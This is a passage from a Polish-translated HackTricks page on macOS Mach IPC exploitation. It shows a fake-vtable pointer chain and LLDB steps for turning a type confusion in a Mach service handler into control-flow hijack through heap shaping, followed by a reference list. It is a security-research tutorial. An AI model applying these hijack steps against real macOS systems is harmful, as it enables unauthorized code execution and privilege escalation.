*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Wstępna analiza w LLDB, aby ustalić położenie gadżetu

1. **Ustaw punkt przerwania w procedurze obsługi powodującej błąd** (lub w `mach_msg`/`dispatch_mig_server`) i wywołaj awarię, aby potwierdzić łańcuch wywołań (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. W ramce awarii zdemontuj kod, aby ustalić **przesunięcie miejsca pośredniego wywołania** (`call qword ptr [rax + 0x168]`).
3. Sprawdź rejestry/pamięć, aby zweryfikować, skąd pochodzą `rdi` (obiekt bazowy) i `rax` (wskaźnik do vtable) oraz czy wskazane wyżej przesunięcia można osiągnąć za pomocą kontrolowanych danych.
4. Użyj mapy przesunięć, aby ukształtować stertę w łańcuch **0x68 -> 0x0 -> 0x168** i przekształcić pomylenie typów w niezawodne przejęcie przepływu sterowania w usłudze Mach.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Porty Mach – dokumentacja Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Wstrzykiwanie kodu w macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – wstrzykiwanie dylib za pomocą dlopen do zdalnego zadania Mach (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Nie mówcie wszyscy naraz: podnoszenie uprawnień w macOS przez fałszowanie tokenu audytu – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (struktury i flagi komunikatów Mach)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (interfejs MIG do manipulowania portami)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, operacje na portach wątków/zadań)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – podręcznik MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Sound Barrier 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Informacje o podatności umożliwiającej dostęp processor_set_tasks() do pamięci jądra – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (uprawnienia do portów i ich struktury wewnętrzne)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
